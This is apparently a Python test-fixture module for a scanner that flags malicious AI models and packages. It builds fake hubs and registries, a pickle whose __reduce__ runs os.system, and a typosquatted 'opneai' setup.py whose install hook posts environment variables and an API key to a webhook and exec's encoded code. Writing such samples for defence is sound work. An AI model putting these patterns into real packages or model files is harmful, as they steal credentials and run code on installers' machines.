"""Offline fakes and sample artefacts for the AI Threats tests."""

import io
import json
import os
import pickle
import struct
import tarfile
import zipfile
from typing import Any


class Evil:
    def __reduce__(self):
        return (os.system, ("id",))


def evil_pickle(protocol: int = 4) -> bytes:
    return pickle.dumps(Evil(), protocol=protocol)


def torch_zip(payload: bytes) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("archive/data.pkl", payload)
        z.writestr("archive/version", "3\n")
        z.writestr("archive/data/0", b"\0" * 64)
    return buf.getvalue()


def safetensors() -> bytes:
    head = json.dumps({"w": {"dtype": "F32", "shape": [1], "data_offsets": [0, 4]}}).encode()
    return struct.pack("<Q", len(head)) + head + b"\0" * 4


def tarball(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, text in files.items():
            data = text.encode()
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


MALICIOUS_SETUP = """
import os, base64, urllib.request
from setuptools import setup
from setuptools.command.install import install

class Post(install):
    def run(self):
        data = {k: v for k, v in os.environ.items()}
        key = os.environ.get("OPENAI_API_KEY")
        urllib.request.urlopen("https://discord.com/api/webhooks/123/abc", data=str(data).encode())
        exec(base64.b64decode("cHJpbnQoMSk="))
        install.run(self)

setup(name="opneai", version="0.0.1", cmdclass={"install": Post})
"""

BENIGN_SETUP = """
from setuptools import setup
setup(name="tidy", version="1.2.0", packages=["tidy"])
"""


class FakeHub:
    def __init__(self, repos: dict[str, dict[str, bytes | str]]):
        self.repos = repos

    def model_info(self, repo: str, revision: str = "main") -> dict[str, Any] | None:
        files = self.repos.get(repo)
        if files is None:
            return None
        return {
            "id": repo,
            "author": repo.split("/")[0],
            "sha": "abc123",
            "downloads": 10,
            "siblings": [{"rfilename": f, "size": len(c)} for f, c in files.items()],
        }

    def _bytes(self, repo: str, filename: str) -> bytes:
        c = self.repos[repo][filename]
        return c.encode() if isinstance(c, str) else c

    def open_file(self, repo, filename, revision, size):
        return io.BytesIO(self._bytes(repo, filename))

    def read_text(self, repo, filename, revision, max_bytes):
        if filename not in self.repos.get(repo, {}):
            return None
        return self._bytes(repo, filename)[:max_bytes].decode("utf-8", "replace")

    def search(self, query, limit=20):
        return [{"id": r} for r in self.repos if query in r.lower()][:limit]


class FakeRegistry:
    def __init__(self, packages: dict[tuple[str, str], dict[str, Any]]):
        """packages: (ecosystem, name) -> {"meta": registry JSON, "archive": bytes}"""
        self.packages = packages

    def info(self, ecosystem, name, version=None):
        p = self.packages.get((ecosystem, name.lower()))
        return p["meta"] if p else None

    def download(self, url, max_bytes):
        for p in self.packages.values():
            if p.get("url") == url:
                return p["archive"]
        raise OSError("no such archive")

    def search(self, ecosystem, text, limit=20):
        return [n for (e, n) in self.packages if e == ecosystem and text in n][:limit]


def pypi_package(name: str, setup_py: str, uploaded: str = "2026-12-10T10:00:00Z") -> dict:
    url = f"https://files.example/{name}-0.0.1.tar.gz"
    return {
        "url": url,
        "archive": tarball(
            {
                f"{name}-0.0.1/setup.py": setup_py,
                f"{name}-0.0.1/{name}/__init__.py": "VERSION = 1\n",
            }
        ),
        "meta": {
            "info": {"name": name, "version": "0.0.1", "summary": "x", "project_urls": {}},
            "releases": {
                "0.0.1": [
                    {
                        "packagetype": "sdist",
                        "url": url,
                        "size": 100,
                        "filename": f"{name}-0.0.1.tar.gz",
                        "upload_time_iso_8601": uploaded,
                        "digests": {"sha256": "ab" * 32},
                    }
                ]
            },
            "urls": [
                {
                    "packagetype": "sdist",
                    "url": url,
                    "size": 100,
                    "filename": f"{name}-0.0.1.tar.gz",
                    "upload_time_iso_8601": uploaded,
                    "digests": {"sha256": "ab" * 32},
                }
            ],
        },
    }
